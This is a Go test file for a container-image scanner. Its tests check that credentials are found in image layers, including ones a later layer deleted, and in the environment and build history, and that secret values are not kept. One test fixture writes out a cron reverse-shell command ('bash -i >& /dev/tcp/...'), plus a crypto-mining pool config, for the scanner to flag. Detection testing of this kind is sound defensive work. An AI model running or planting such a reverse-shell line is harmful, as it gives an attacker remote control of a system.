package collect

import (
	"strings"
	"testing"

	v1 "github.com/google/go-containerregistry/pkg/v1"

	"github.com/radmike78/scanner/pkg/contentscan"
)

// fake builds a value with the form of a credential that is not one, a
// piece at a time, so that this repository holds nothing that reads as one.
func fake(prefix string, n int) string {
	const pool = "k7Qz2mXv9LpB4tRc8YhN3wJd6GsF5aUe1HnTq0VbZyWx"
	var b strings.Builder
	b.WriteString(prefix)
	for i := 0; b.Len() < len(prefix)+n; i++ {
		b.WriteByte(pool[(i*7+len(prefix))%len(pool)])
	}
	return b.String()
}

func where(hits []contentscan.Hit) string {
	var out []string
	for _, h := range hits {
		s := h.Path + " " + h.Rule
		if h.Buried {
			s += " (removed later)"
		}
		out = append(out, s)
	}
	return strings.Join(out, "; ")
}

// A credential left in an image is found where it is. One that a later
// layer deleted is no longer shown by the image, and is still in it for
// anyone who pulls it: that is said too, and said differently.
func TestCredentialsAreFoundIncludingOnesALaterLayerRemoved(t *testing.T) {
	key := "-----BEGIN " + "OPENSSH PRIVATE KEY-----\nb3Bl\n"
	token := fake("gh"+"p_", 36)
	v, err := walk([]v1.Layer{
		layer(t, map[string]string{
			"root/.ssh/id_ed25519":                  key,
			"app/.env":                              "GITHUB_TOKEN=" + token + "\nDEBUG=true\n",
			"app/config/database.yml":               "production:\n  password: " + fake("", 18) + "\n",
			"usr/share/doc/openssh/examples/key":    key,
			"app/node_modules/lib/test/fixture.pem": key,
		}),
		// The build "cleaned up": the key is deleted and the settings file
		// rewritten without the token.
		layer(t, map[string]string{"root/.ssh/.wh.id_ed25519": "", "app/.env": "DEBUG=true\n"}),
	}, DefaultMaxLayerBytes)
	if err != nil {
		t.Fatal(err)
	}
	f := v.facts()
	got := where(f.Secrets)
	want := "/app/config/database.yml password-in-settings; /app/.env github-token (removed later); /root/.ssh/id_ed25519 private-key (removed later)"
	if got != want {
		t.Fatalf("\n got %s\nwant %s", got, want)
	}
	for _, h := range f.Secrets {
		if strings.Contains(h.What+h.Name+h.Path+h.Rule, token) || strings.Contains(h.What+h.Name, "b3Bl") {
			t.Errorf("a value was kept: %+v", h)
		}
	}
	if f.Secrets[0].Line != 2 || f.Secrets[0].Name != "password" || f.Secrets[0].Confidence != contentscan.Likely || f.Secrets[1].Confidence != contentscan.Confirmed {
		t.Errorf("what is said about each: %+v", f.Secrets)
	}
}

// A file rewritten in a later layer with the same credential still in it
// is one credential, in the file, not two.
func TestACredentialStillInItsFileIsSaidOnce(t *testing.T) {
	line := "TOKEN=" + fake("gl"+"pat-", 22) + "\n"
	v, err := walk([]v1.Layer{
		layer(t, map[string]string{"srv/app/.env": line}),
		layer(t, map[string]string{"srv/app/.env": line + "MODE=production\n"}),
	}, DefaultMaxLayerBytes)
	if err != nil {
		t.Fatal(err)
	}
	if got := where(v.facts().Secrets); got != "/srv/app/.env gitlab-token" {
		t.Errorf("%s", got)
	}
}

// A whole directory removed by a later layer takes the files in it out of
// view the same way.
func TestADirectoryRemovedLaterStillCounts(t *testing.T) {
	v, err := walk([]v1.Layer{
		layer(t, map[string]string{"build/secrets/deploy.key": "-----BEGIN " + "RSA PRIVATE KEY-----\n", "build/readme.txt": "notes"}),
		layer(t, map[string]string{".wh.build": ""}),
	}, DefaultMaxLayerBytes)
	if err != nil {
		t.Fatal(err)
	}
	if got := where(v.facts().Secrets); got != "/build/secrets/deploy.key private-key (removed later)" {
		t.Errorf("%s", got)
	}
}

func TestSignsOfHarmAreFoundByNameAndByContent(t *testing.T) {
	v, err := walk([]v1.Layer{layer(t, map[string]string{
		"tmp/.cache/xmrig":    "\x7fELF not really",
		"etc/cron.d/refresh":  "* * * * * root bash -i >& /dev/tcp/203.0.113.9/9001 0>&1\n",
		"opt/svc/config.json": `{"pools":[{"url":"stratum+tcp://pool.example.org:4444"}]}`,
		"usr/bin/curl":        "\x7fELF",
		"etc/ld.so.preload":   "",
	})}, DefaultMaxLayerBytes)
	if err != nil {
		t.Fatal(err)
	}
	f := v.facts()
	if got := where(f.Suspicious); got != "/etc/cron.d/refresh reverse-shell; /etc/ld.so.preload preload-everywhere; /opt/svc/config.json mining-pool; /tmp/.cache/xmrig known-bad-name" {
		t.Errorf("%s", got)
	}
	if len(f.Secrets) != 0 {
		t.Errorf("signs of harm were counted as credentials: %+v", f.Secrets)
	}
}

// The environment and the build history are where a credential ends up
// when it is passed to a build. They are read by name; nothing is copied.
func TestCredentialsInTheEnvironmentAndBuildHistory(t *testing.T) {
	token, pass := fake("sk"+"-ant-", 44), fake("", 20)
	cfg := &v1.ConfigFile{}
	cfg.Config.Env = []string{"PATH=/usr/bin", "LANG=C.UTF-8", "ANTHROPIC_API_KEY=" + token, "DB_PASSWORD=" + pass, "DB_PASSWORD_FILE=/run/secrets/db", "APP_SECRET=${APP_SECRET}"}
	cfg.History = []v1.History{
		{CreatedBy: "/bin/sh -c #(nop) ARG NPM_TOKEN"},
		{CreatedBy: "|1 NPM_TOKEN=" + fake("npm"+"_", 36) + " /bin/sh -c npm ci"},
		{CreatedBy: `RUN /bin/sh -c git clone https://ci:` + fake("", 16) + `@git.corp.internal/app.git # buildkit`},
		{CreatedBy: "ENV DB_PASSWORD=" + pass},
		{CreatedBy: "RUN /bin/sh -c apt-get update && apt-get install -y curl"},
	}
	c := imageConfig(cfg)
	got := where(c.Secrets)
	want := "the image's environment anthropic-key; the image's environment password-in-environment; the image's build history npm-token; the image's build history address-with-password"
	if got != want {
		t.Fatalf("\n got %s\nwant %s", got, want)
	}
	if c.Secrets[0].Name != "ANTHROPIC_API_KEY" || c.Secrets[1].Name != "DB_PASSWORD" || c.Secrets[2].Name != "NPM_TOKEN" {
		t.Errorf("what each was called: %+v", c.Secrets)
	}
	for _, h := range c.Secrets {
		if strings.Contains(h.Name+h.What+h.Path, token) || strings.Contains(h.Name+h.What+h.Path, pass) {
			t.Errorf("a value was kept: %+v", h)
		}
	}
}
